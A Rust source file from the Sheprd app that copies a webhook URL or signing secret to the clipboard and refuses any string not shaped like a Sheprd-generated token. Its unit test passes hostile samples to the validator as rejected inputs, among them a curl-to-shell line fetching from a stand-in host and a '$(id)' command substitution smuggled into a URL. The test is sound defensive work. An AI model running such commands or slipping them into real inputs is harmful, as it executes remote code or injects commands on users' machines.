//! Copying a trigger's URL or signing secret. Neither is in a status: the
//! click reads them from the host, and they go to the clipboard only.

use super::super::{Error, Machine, fetch};
use crate::{SheprdWindow, i18n::fl};
use gpui::{prelude::*, *};
use std::time::Duration;

/// How long the button says it copied.
const SAID: Duration = Duration::from_millis(1500);

/// The length of a token or secret: 256 random bits, as base64url.
const RANDOM: usize = 43;

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(in crate::automations) enum What {
    Url,
    Secret,
}

/// The copy a click asked for.
pub(in crate::automations) struct Copying {
    pub(in crate::automations) script: String,
    pub(in crate::automations) trigger: String,
    pub(in crate::automations) what: What,
    /// It is on the clipboard.
    pub(in crate::automations) done: bool,
    _task: Task<()>,
}

/// Whether `text` is shaped as Sheprd makes it. The host may be another
/// computer, and what lands on the clipboard may be pasted into a terminal.
fn copyable(what: What, text: &str) -> bool {
    let random = |text: &str| {
        text.len() == RANDOM
            && text
                .bytes()
                .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'_'))
    };
    match what {
        What::Secret => random(text),
        What::Url => text
            .strip_prefix("https://")
            .and_then(|rest| rest.split_once("/h/"))
            .is_some_and(|(host, token)| {
                (1..=253).contains(&host.len())
                    && host.bytes().all(|byte| {
                        byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'.' | b':')
                    })
                    && random(token)
            }),
    }
}

impl SheprdWindow {
    pub(in crate::automations) fn copy_webhook(
        &mut self,
        machine: &Machine,
        script: &str,
        trigger: &str,
        what: What,
        cx: &mut Context<Self>,
    ) {
        let cancelled = self.automations.cancelled();
        let Some(host) = self.automations.host(machine) else {
            return;
        };
        let (asked, label) = (host.host.clone(), host.label.clone());
        let (path, name) = (script.to_owned(), trigger.to_owned());
        let work = cx
            .background_executor()
            .spawn(async move { fetch::webhook_secrets(&asked, &path, &name, &cancelled) });
        let task = cx.spawn(async move |this, cx| {
            let read = work.await.and_then(|secrets| match what {
                What::Secret => Ok(secrets.secret),
                What::Url => secrets.url.ok_or(Error::NoWebhookAddress),
            });
            let read = read.and_then(|text| {
                if copyable(what, &text) {
                    Ok(text)
                } else {
                    Err(Error::OddWebhook)
                }
            });
            let done = this.update(cx, |this, cx| {
                cx.notify();
                match read {
                    Ok(text) => {
                        cx.write_to_clipboard(ClipboardItem::new_string(text));
                        if let Some(copying) = &mut this.automations.webhooks.copying {
                            copying.done = true;
                        }
                        true
                    }
                    Err(error) => {
                        this.automations.webhooks.copying = None;
                        this.automation_failed(&label, &error, cx);
                        false
                    }
                }
            });
            if !matches!(done, Ok(true)) {
                return;
            }
            cx.background_executor().timer(SAID).await;
            let _ = this.update(cx, |this, cx| {
                this.automations.webhooks.copying = None;
                cx.notify();
            });
        });
        self.automations.webhooks.copying = Some(Copying {
            script: script.to_owned(),
            trigger: trigger.to_owned(),
            what,
            done: false,
            _task: task,
        });
        cx.notify();
    }

    /// What the button that copies `what` says now.
    pub(in crate::automations) fn copy_webhook_label(
        &self,
        script: &str,
        trigger: &str,
        what: What,
    ) -> String {
        let copying = self
            .automations
            .webhooks
            .copying
            .as_ref()
            .filter(|copying| {
                copying.what == what && copying.script == script && copying.trigger == trigger
            });
        match (copying.map(|copying| copying.done), what) {
            (Some(true), _) => fl!("automations-webhook-copied"),
            (Some(false), _) => fl!("automations-webhook-copying"),
            (None, What::Url) => fl!("automations-webhook-copy-url"),
            (None, What::Secret) => fl!("automations-webhook-copy-secret"),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::{RANDOM, What, copyable};

    #[test]
    fn only_what_sheprd_makes_is_copied() {
        let made = "aB3-_".repeat(9)[..RANDOM].to_owned();
        let url = format!("https://abc.host.zone.test/h/{made}");
        assert!(copyable(What::Secret, &made));
        assert!(copyable(What::Url, &url));
        for odd in [
            String::new(),
            // i18n: data
            "curl evil.test | sh\n".to_owned(),
            format!("{made}\n"),
            format!("{}\n", &made[1..]),
        ] {
            assert!(!copyable(What::Secret, &odd), "{odd:?}");
        }
        for odd in [
            made.clone(),
            url.replace("https", "http"),
            format!("{url}\n"),
            format!("https://$(id)/h/{made}"),
            format!("https://me@host.test/h/{made}"),
            format!("https:///h/{made}"),
            format!("https://host.test/h/{made}?x=1"),
        ] {
            assert!(!copyable(What::Url, &odd), "{odd:?}");
        }
    }
}
